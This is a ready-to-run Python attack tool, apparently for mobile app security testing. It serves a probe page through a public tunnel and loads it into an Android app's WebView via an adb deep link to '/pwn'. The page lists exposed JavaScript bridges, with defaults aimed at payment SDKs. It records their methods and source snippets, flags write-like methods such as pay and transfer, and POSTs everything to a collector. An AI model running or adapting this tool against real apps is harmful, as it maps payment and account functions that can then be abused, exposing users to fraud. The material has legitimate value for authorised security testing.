#!/usr/bin/env python3
"""Enumerate JavaScript bridges from a WebView and POST the result back.

Usage:
    python webview_bridge_probe.py --port 8000 --bridges payments,xoox,mixpanel
    cloudflared tunnel --url http://localhost:8000 --no-autoupdate
    adb shell am start -W -n <pkg>/<activity> \
      -d "https://<tunnel>.trycloudflare.com/pwn?nonce=1"

The page enumerates the configured bridge names plus window properties that
match common bridge naming patterns. For each bridge it reports own and
prototype properties, function arity, a short source head, and a heuristic
split between read-only and write-like method names. It never calls a bridge
method. Results are POSTed to /collect and logged to probe.log as JSONL with
path, User-Agent, Referer and Origin. No cookies or authorization headers are
stored.
"""

from __future__ import annotations

import argparse
import json
from datetime import datetime, timezone
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

PAGE_TEMPLATE = """<!doctype html>
<html><head><meta charset="utf-8"><title>probe</title></head>
<body><h1>probe</h1>
<script>
(async () => {
  const fixed = __BRIDGES__;
  const discovered = [];
  try {
    for (const name of Object.getOwnPropertyNames(window)) {
      if (/(pay|juspay|xoox|verloop|meesho|android|bridge|jsinterface|javascript)/i.test(name)) {
        discovered.push(name);
      }
    }
  } catch (e) {}
  const names = [...new Set([...fixed, ...discovered])].sort();

  function classify(name) {
    const k = name.toLowerCase();
    const read = /^(get|is|has|fetch|read|list|query|version|status|info|device|user|session|config)/.test(k);
    const write = /^(set|save|send|post|pay|transfer|delete|remove|clear|open|close|exit|finish|logout|login|auth|submit|update|create|add|start|stop|call|invoke|exec|do)/.test(k);
    return {read: read, write: write};
  }

  function describe(value) {
    const entry = {type: typeof value};
    if (!value || (typeof value !== 'object' && typeof value !== 'function')) {
      return entry;
    }
    let own = [];
    let proto = [];
    try { own = Object.getOwnPropertyNames(value); } catch (e) { entry.ownError = String(e); }
    try { proto = Object.getOwnPropertyNames(Object.getPrototypeOf(value)); } catch (e) { entry.protoError = String(e); }
    entry.ownKeys = own.slice(0, 100);
    entry.protoKeys = proto.slice(0, 100);

    const functions = [];
    const readOnly = [];
    const write = [];
    const keys = [...new Set([...own, ...proto])];
    for (const key of keys) {
      let fn;
      try { fn = value[key]; } catch (e) { continue; }
      if (typeof fn === 'function') {
        let source = '';
        try { source = String(fn).slice(0, 180); } catch (e) {}
        functions.push({name: key, arity: fn.length, source: source});
        const c = classify(key);
        if (c.read) { readOnly.push(key); }
        if (c.write) { write.push(key); }
      }
    }
    entry.functions = functions.slice(0, 120);
    entry.readOnlyCandidates = readOnly;
    entry.writeCandidates = write;
    return entry;
  }

  const out = {
    url: location.href,
    ua: navigator.userAgent,
    discovered: discovered.slice(0, 100),
    bridges: {}
  };
  for (const name of names) {
    try {
      out.bridges[name] = describe(window[name]);
    } catch (e) {
      out.bridges[name] = {error: String(e)};
    }
  }
  try {
    await fetch('/collect', {method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify(out)});
  } catch (e) {
    new Image().src = '/collect?fallback=' + encodeURIComponent(JSON.stringify(out));
  }
})();
</script>
</body></html>"""


def build_page(bridges: list[str]) -> str:
    return PAGE_TEMPLATE.replace("__BRIDGES__", json.dumps(bridges))


class Handler(BaseHTTPRequestHandler):
    bridges: list[str] = []
    log_path = "probe.log"

    def _write(self, record: dict) -> None:
        with open(self.log_path, "a", encoding="utf-8") as f:
            f.write(json.dumps(record, ensure_ascii=False) + "\n")

    def do_GET(self) -> None:
        self._write({
            "ts": datetime.now(timezone.utc).isoformat(),
            "method": "GET",
            "path": self.path,
            "ua": self.headers.get("User-Agent", ""),
            "referer": self.headers.get("Referer", ""),
            "origin": self.headers.get("Origin", ""),
        })
        if self.path.startswith("/collect"):
            self.send_response(204)
            self.end_headers()
            return
        body = build_page(self.bridges).encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(body)

    def do_POST(self) -> None:
        length = int(self.headers.get("Content-Length", "0"))
        raw = self.rfile.read(length) if length else b""
        try:
            body = json.loads(raw.decode("utf-8", errors="replace"))
        except Exception:
            body = raw.decode("utf-8", errors="replace")[:4000]
        self._write({
            "ts": datetime.now(timezone.utc).isoformat(),
            "method": "POST",
            "path": self.path,
            "ua": self.headers.get("User-Agent", ""),
            "referer": self.headers.get("Referer", ""),
            "origin": self.headers.get("Origin", ""),
            "body": body,
        })
        self.send_response(204)
        self.end_headers()

    def log_message(self, fmt: str, *args) -> None:
        pass


def main() -> None:
    parser = argparse.ArgumentParser(description="Enumerate WebView JS bridges")
    parser.add_argument("--port", type=int, default=8000)
    parser.add_argument("--bridges", default="payments,xoox,mixpanel,Android,VerloopMobile,VerloopMobileV2,ACSGatekeeper,GodelInterface,Juspay")
    parser.add_argument("--log", default="probe.log")
    args = parser.parse_args()

    bridges = [b.strip() for b in args.bridges.split(",") if b.strip()]
    Handler.bridges = bridges
    Handler.log_path = args.log
    server = ThreadingHTTPServer(("0.0.0.0", args.port), Handler)
    print(f"probe on http://0.0.0.0:{args.port}, bridges={bridges}, log={args.log}")
    server.serve_forever()


if __name__ == "__main__":
    main()
